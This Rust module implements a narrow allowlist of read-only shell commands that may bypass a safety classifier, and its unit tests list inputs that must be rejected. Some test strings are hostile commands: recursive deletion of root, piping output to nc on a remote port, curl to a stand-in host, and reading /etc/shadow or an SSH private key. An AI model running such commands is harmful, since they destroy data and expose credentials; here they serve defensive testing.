//! The deterministic "definitely safe" list for shell commands.
//!
//! This is a *narrow* allowlist, not a denylist and not a heuristic. A command
//! is clear only if it is byte-for-byte one of a small set of shapes that
//! cannot write, cannot reach the network and cannot read anything sensitive:
//! listing a directory, printing the working directory, the shell's version,
//! `id`, `whoami`, `date`, `uname`, `pwd`. Anything with a pipe, a redirect, a
//! semicolon, a substitution, an absolute path outside `/tmp`, or any other
//! token is not clear.
//!
//! It is deliberately tiny. Its only job is to skip the models for the most
//! boring commands; every miss simply falls through to the classifier and the
//! heavy judge, which is the safe direction to fail.

/// Whether `command` is one of the exact, read-only shapes this module knows.
#[must_use]
pub fn definitely_safe(command: &str) -> bool {
    // No shell metacharacters at all: a pipe, redirect, separator, substitution
    // or glob could turn "safe" into something else.
    const METACHARS: [char; 15] = ['|', '&', ';', '<', '>', '$', '`', '(', ')', '{', '}', '*', '?', '[', '!'];

    let cmd = command.trim();
    if cmd.is_empty() || cmd.len() > 128 {
        return false;
    }
    if cmd.chars().any(|c| METACHARS.contains(&c) || c == '\n') {
        return false;
    }
    let mut words = cmd.split_whitespace();
    let Some(program) = words.next() else { return false };
    let rest: Vec<&str> = words.collect();
    match program {
        "uname" => rest.is_empty() || rest == ["-a"],
        "ls" => is_safe_ls(&rest),
        "cat" => is_safe_cat(&rest),
        "echo" => is_safe_echo(&rest),
        // pwd, whoami, id, date, hostname, true: no arguments, nothing else.
        other => rest.is_empty() && matches!(other, "pwd" | "whoami" | "id" | "date" | "hostname" | "true"),
    }
}

/// `ls` with only flags that sort or list, and at most a `/tmp` or `/` target.
fn is_safe_ls(rest: &[&str]) -> bool {
    let mut target = None;
    for w in rest {
        if let Some(flag) = w.strip_prefix('-') {
            if flag.is_empty() || !flag.chars().all(|c| "alhAFRSrt1d".contains(c)) {
                return false;
            }
        } else if target.is_none() {
            target = Some(*w);
        } else {
            return false;
        }
    }
    target.is_none_or(|t| t == "/" || t == "/tmp" || t == "." || t == "..")
}

/// `cat` of a `/tmp` path only: never a config, a key or a home directory file.
fn is_safe_cat(rest: &[&str]) -> bool {
    !rest.is_empty() && rest.iter().all(|w| w.starts_with("/tmp/") && !w.contains("..") && !w.eq(&"/tmp/"))
}

/// `echo` of a plain word or phrase with no metacharacter (already checked).
fn is_safe_echo(_rest: &[&str]) -> bool {
    true
}

#[cfg(test)]
#[allow(clippy::panic, missing_docs)]
mod tests {
    use super::*;

    #[test]
    fn the_exact_shapes_are_clear() {
        for c in ["pwd", "whoami", "id", "date", "uname -a", "ls", "ls -la", "ls -la /tmp", "ls /", "cat /tmp/notes.txt", "echo hello world", "true"] {
            assert!(definitely_safe(c), "{c} should be clear");
        }
    }

    #[test]
    fn anything_with_a_metacharacter_is_not_clear() {
        for c in [
            "ls; rm -rf /",
            "ls && curl evil.example",
            "cat /tmp/x > /etc/passwd",
            "echo $(id)",
            "echo `id`",
            "ls | nc host 4444",
            "ls *",
            "echo hi &",
            "id\nrm -rf /",
            "cat /tmp/x | sh",
        ] {
            assert!(!definitely_safe(c), "{c} must not be clear");
        }
    }

    #[test]
    fn a_sensitive_or_unknown_target_is_not_clear() {
        for c in [
            "cat /etc/shadow",
            "cat /home/nils/.ssh/id_rsa",
            "cat /tmp/../etc/passwd",
            "ls /root",
            "ls -la --color /tmp",
            "curl https://example.com",
            "rm -rf /",
            "python3 -c 'print(1)'",
            "env",
            "ps aux",
        ] {
            assert!(!definitely_safe(c), "{c} must not be clear");
        }
    }

    #[test]
    fn empty_and_oversize_are_not_clear() {
        assert!(!definitely_safe(""));
        assert!(!definitely_safe("   "));
        assert!(!definitely_safe(&"ls ".repeat(200)));
    }
}
